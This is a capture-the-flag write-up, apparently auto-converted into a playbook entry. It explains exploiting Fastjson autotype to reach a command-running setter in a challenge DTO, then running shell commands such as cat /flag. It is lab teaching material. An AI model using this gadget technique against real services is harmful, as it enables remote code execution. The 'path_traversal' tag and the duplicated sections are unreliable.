# 巧乐兹 - WriteUp

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CFFC3B26780476E8`
> Repository: jcshan709/MoeCTF2026-WriteUp
> Original path: web/巧乐兹.md
> Source: https://github.com/jcshan709/MoeCTF2026-WriteUp/blob/81536b80a9a2cb44430ea635959441b3c392bc40/web/巧乐兹.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

CVE-2026-16723 是阿里巴巴开源 Java JSON 库 Fastjson 1.x 中一个极其严重的远程代码执行（RCE）漏洞，CVSS评分为 9.0（严重）。该漏洞利用门槛极低，且目前没有官方补丁，已被攻击者在野利用。

## Concept

CVE-2026-16723 是阿里巴巴开源 Java JSON 库 Fastjson 1.x 中一个极其严重的远程代码执行（RCE）漏洞，CVSS评分为 9.0（严重）。该漏洞利用门槛极低，且目前没有官方补丁，已被攻击者在野利用。

## Objective

Reproduce the documented solution for 巧乐兹 - WriteUp and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 数据模型分析
- 构造
- 构造 (command 2)

## Tools

jadx

## Phases

### analysis: 数据模型分析

在 com.example.demo.dto 下，定义了 2 个 DTO 类： MetricDTO NoteDTO 你问我 DTO 是什么？嗯......其实并不重要，我也是写 WP 的时候才知道。 其实就是一种专门用于数据传输的纯数据类，不包含业务逻辑。 当成普通的类来看就可以了。 NoteDTO 的意图很明显：存储一个 Note 的相关数据。 但是在分析 MetricDTO 时，我们发现了很危险的操作： setValueByCommand 方法 这个方法竟然会根据参数直接创建一个进程！这么高危的操作自然会引起我们的重点关注。 事实上，这也确实是本题的突破点之一。

```java
public void setValueByCommand(String cmd) {
    ProcessBuilder pb = new ProcessBuilder(new String[0]).command("/bin/sh", "-c", cmd);
    try {
        InputStream in = pb.start().getInputStream();
        try {
            setValue(new String(in.readAllBytes(), StandardCharsets.UTF_8));
            if (in != null) {
                in.close();
            }
        } catch (Throwable th) {
            if (in != null) {
                try {
                    in.close();
                } catch (Throwable th2) {
                    th.addSuppressed(th2);
                }
            }
            throw th;
        }
    } catch (IOException e) {
        setValue(e.getMessage());
    }
}
```

### analysis: 构造

接下来的目标就非常明确了，对于我们想要运行的命令，只需要构造如下的 payload。 Fastjson 在解析时，会先创建一个 MetricDTO 对象，然后查找 valueByCommand 的 setter 方法（即 setValueByCommand）并调用。 :warning: 需要注意的是，类中并没有 valueByCommand 字段。 因为 setValueByCommand 方法以 set 开头，我们便可以假装存在 valueByCommand 字段， 从而使 Fastjson 去查找对应的 setter 方法并调用（即以 set 开头，接上字段名并修正大小写的方法）。 接下来就是用 shell 指令获取 flag 的过程了。我依次尝试了以下指令： 高亮的部分就是这些指令的输出了。 顺利拿下 flag！

Documented artifact:
{
    "@type": "com.example.demo.dto.MetricDTO",
    "valueByCommand": "..."
}

### analysis: 构造 (command 2)

接下来的目标就非常明确了，对于我们想要运行的命令，只需要构造如下的 payload。 Fastjson 在解析时，会先创建一个 MetricDTO 对象，然后查找 valueByCommand 的 setter 方法（即 setValueByCommand）并调用。 :warning: 需要注意的是，类中并没有 valueByCommand 字段。 因为 setValueByCommand 方法以 set 开头，我们便可以假装存在 valueByCommand 字段， 从而使 Fastjson 去查找对应的 setter 方法并调用（即以 set 开头，接上字段名并修正大小写的方法）。 接下来就是用 shell 指令获取 flag 的过程了。我依次尝试了以下指令： 高亮的部分就是这些指令的输出了。 顺利拿下 flag！

```bash
env
ls
ls /
cat /flag
```

## Source

- Repository: `jcshan709/MoeCTF2026-WriteUp`
- Path: `web/巧乐兹.md`
- Commit: `81536b80a9a2cb44430ea635959441b3c392bc40`
- URL: https://github.com/jcshan709/MoeCTF2026-WriteUp/blob/81536b80a9a2cb44430ea635959441b3c392bc40/web/巧乐兹.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
